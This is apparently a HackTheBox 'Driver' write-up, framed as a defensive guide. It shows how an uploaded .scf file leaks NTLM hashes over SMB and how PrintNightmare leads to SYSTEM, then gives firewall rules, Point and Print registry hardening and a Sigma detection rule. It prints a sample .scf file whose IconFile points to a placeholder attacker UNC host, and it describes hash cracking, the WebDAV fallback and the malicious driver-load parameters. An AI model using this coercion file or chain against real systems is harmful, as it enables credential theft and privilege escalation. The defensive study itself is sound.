---
title: "HTB — Driver: Blocking Untrusted Print Drivers & Outbound SMB Egress"
description: "Blocking outbound TCP 445 at egress firewalls and restricting Point and Print policies — practical walkthrough, root-cause analysis, and defensive engineering checklist."
pubDate: "2024-01-19"
slug: "htb-driver-smb-scf-and-printer-driver-hardening"
category: "Linux"
series: "hackthebox"
seriesOrder: 30
difficulty: "Beginner"
tags: ["hackthebox", "networking", "priv-esc", "blue-team"]
officialUrl: "https://profile.hackthebox.com/profile/01a2bbfa-b13a-760c-942d-f93a41c479c3"
featured: false
comments: true
readingTime: 5
---

A printer firmware upload portal looks like mundane enterprise plumbing—until you realize the upload folder is backed by an SMB share and the Print Spooler lets non-administrators load unsigned print drivers. **HTB — Driver** shows how two legacy Windows behaviors, Explorer's automatic UNC icon resolution and permissive Point and Print defaults, connect an ordinary web upload directly to `NT AUTHORITY\SYSTEM`.

![Suisei Intro](/assets/images/picoctf/suisei-9.gif)

---

## From Firmware Upload to SYSTEM: The Two-Stage Windows Chain

The attack path in **Driver** requires zero memory corruption on the web tier and zero user clicks on an executable:

```text
Web firmware portal ─▶ writes upload to SMB-backed folder
                             │
     Explorer lists folder ──┴─▶ parses .scf IconFile=\\attacker\x.ico
                                         │
              Outbound TCP 445 (Net-NTLMv2) ─▶ cracked creds ─▶ WinRM
                                                                  │
                                  RpcAddPrinterDriverEx (spoolsv.exe) ─▶ SYSTEM
```

First, writing a Windows Shell Command File (`.scf`) into a directory browsed by Explorer triggers an automatic outbound SMB connection (`TCP 445`) to fetch `IconFile`, leaking the viewing account's Net-NTLMv2 challenge-response hash. Second, once that credential buys a WinRM foothold, an unhardened Print Spooler (**CVE-2021-34527**, PrintNightmare) allows a low-privilege user to load an arbitrary DLL directly into `spoolsv.exe`. Neither step requires phishing a user into clicking a macro or exploiting a memory-safety flaw in IIS—both rely entirely on default Windows file-preview and printer-management trust assumptions.

---

## How Explorer Turns `.scf` Files Into Outbound SMB Coercion

When Windows Explorer opens or refreshes a directory, it renders custom folder and shortcut icons without waiting for any user click. Even an automated shell view or background Explorer session enumerating a shared folder resolves icon metadata immediately. Any `.scf`, `.url`, `.lnk`, `.library-ms`, or `.searchConnector-ms` file containing a remote UNC path instructs Explorer to pass the target through the Windows Multiple UNC Provider (`MUP`) and the SMB redirector (`mrxsmb.sys`):

```ini
; Example of a UNC-coercive .scf artifact (for defensive analysis only)
[Shell]
Command=2
IconFile=\\10.10.x.x\audit-share\preview.ico
[Taskbar]
Command=ToggleDesktop
```

As soon as the host reaches `10.10.x.x:445`, Windows completes an SMB2 `NEGOTIATE` and initiates NTLM `SESSION_SETUP`, sending a `Type 3` (`NTLMSSP_AUTH`) message carrying the signed-in user's Net-NTLMv2 challenge-response hash (`HMAC-MD5` over the server challenge and client blob). While a Net-NTLMv2 response cannot be reused directly like a raw NT hash in pass-the-hash, weak passwords crack quickly offline (`hashcat -m 5600`), and inside an Active Directory domain lacking SMB signing or Extended Protection for Authentication (EPA), that live exchange can be relayed to another host. Watch for one subtle edge case too: if outbound `TCP 445` is blocked **but** the `WebClient` service is running on the endpoint, UNC paths formatted with `@80` or `@SSL` silently fall back to WebDAV over HTTP or HTTPS.

---

## Upload Isolation and Outbound SMB Egress Controls

Breaking UNC coercion takes three layers so no single misconfigured web form leaks domain or local credentials:

1. **Strict extension & content-type allowlisting:** A firmware portal should accept only expected extensions (such as `.bin` or signed `.cab`) and explicitly reject `.scf`, `.url`, `.lnk`, `.library-ms`, and `.searchConnector-ms` before writing to disk.
2. **Keep uploads off Explorer-watched shares:** Store user uploads in object storage or a non-SMB staging directory with randomized UUID filenames—never inside a share opened interactively by a Windows shell or scheduled GUI session.
3. **Block outbound SMB and disable `WebClient`:** Servers and workstations rarely need to initiate SMB connections to external subnets, and disabling `WebClient` closes the HTTP WebDAV fallback.

Apply host-level outbound SMB blocks via PowerShell (and mirror them on perimeter firewalls):

```powershell
# Block outbound SMB (TCP 445) and NetBIOS (TCP 139)
New-NetFirewallRule `
  -DisplayName "Block-Outbound-SMB-445" `
  -Direction Outbound `
  -Protocol TCP `
  -RemotePort 445 `
  -Action Block `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Block-Outbound-NetBIOS-139" `
  -Direction Outbound `
  -Protocol TCP `
  -RemotePort 139 `
  -Action Block `
  -Profile Any

# Disable WebClient on servers that never mount WebDAV shares
Stop-Service -Name WebClient -ErrorAction SilentlyContinue
Set-Service -Name WebClient -StartupType Disabled
```

---

## Locking Down Print Spooler & Point and Print Policies

Under **PrintNightmare** (`CVE-2021-34527`), the `Spooler` service exposes `RpcAddPrinterDriverEx` over the MS-RPRN RPC interface. Before Microsoft's `KB5005652` hardening—or whenever Group Policy leaves `RestrictDriverInstallationToAdministrators = 0` or sets `NoWarningNoElevationOnInstall = 1`—a standard user can pass a `DRIVER_INFO_2` structure (`pDriverPath`, `pDataFile`, `pConfigFile`) with `APD_COPY_FROM_DIRECTORY` and `APD_INSTALL_WARNED_DRIVER`. That causes `spoolsv.exe` to copy an attacker-supplied DLL into `C:\Windows\System32\spool\drivers\x64\3\` and load it directly inside `spoolsv.exe` as `NT AUTHORITY\SYSTEM`. Note that configuring `PackagePointAndPrintServerList` alone is insufficient if `RestrictDriverInstallationToAdministrators` remains disabled (`0`).

Disable `Spooler` outright on servers that do not print (especially domain controllers), or enforce admin-only driver installation everywhere else:

```powershell
# Option A: Disable Print Spooler on servers that do not host printers
Stop-Service -Name Spooler -Force
Set-Service -Name Spooler -StartupType Disabled

# Option B: On print clients/servers, enforce admin-only driver installs (KB5005652)
$ppPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
New-Item -Path $ppPath -Force | Out-Null
Set-ItemProperty -Path $ppPath -Name "RestrictDriverInstallationToAdministrators" -Value 1 -Type DWord
Set-ItemProperty -Path $ppPath -Name "NoWarningNoElevationOnInstall" -Value 0 -Type DWord
Set-ItemProperty -Path $ppPath -Name "UpdatePromptSettings" -Value 0 -Type DWord

Get-ItemProperty -Path $ppPath | Select-Object RestrictDriverInstallationToAdministrators, NoWarningNoElevationOnInstall, UpdatePromptSettings
```

Expected audit output on a compliant endpoint:

```text
RestrictDriverInstallationToAdministrators : 1
NoWarningNoElevationOnInstall              : 0
UpdatePromptSettings                       : 0
```

---

## Telemetry: Catching Coercion and Anomalous Driver Loads

Even after tightening Group Policy and egress rules, defenders need high-signal visibility across both halves of the kill chain. On Windows hosts, look for three corroborating indicators: unexpected outbound `445/tcp` connections initiated by desktop or print processes such as `explorer.exe` or `spoolsv.exe` (Sysmon `Event ID 3`), new DLL writes inside `C:\Windows\System32\spool\drivers\` (Sysmon `Event ID 11`), and driver installation records in the `Microsoft-Windows-PrintService/Admin` log (`Event ID 316` when a driver is added or updated, and `Event ID 808` when an unsigned or blocked driver load fails):

```yaml
title: Unexpected Outbound SMB Connection from Shell or Spooler
status: stable
logsource:
  category: network_connection
  product: windows
detection:
  selection:
    Initiated: 'true'
    DestinationPort: 445
    Image|endswith:
      - '\explorer.exe'
      - '\spoolsv.exe'
  filter_private_rfc1918:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
  condition: selection and not filter_private_rfc1918
level: high
```

In production Active Directory environments, combine this detection rule with three baseline posture checks:

- **Enforce SMB signing everywhere:** Run `Get-SmbServerConfiguration | Select-Object RequireSecuritySignature` and require signing via GPO on both servers and workstations so coerced NTLM exchanges cannot be relayed laterally.
- **Require Extended Protection for Authentication (EPA):** Enable EPA on ADCS, WinRM, and IIS endpoints to bind NTLM/Kerberos authentication to the outer TLS channel.
- **Audit Point and Print drift regularly:** Periodically query `HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint` across all endpoints to ensure no legacy printer deployment GPO re-enabled `NoWarningNoElevationOnInstall=1` or cleared `RestrictDriverInstallationToAdministrators=1`.
- **Minimize Print Spooler footprint:** On servers that only host web portals or APIs, keeping `Spooler` stopped and disabled removes the entire `MS-RPRN` RPC attack surface permanently.

Until next time — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/krypton/sui.gif)
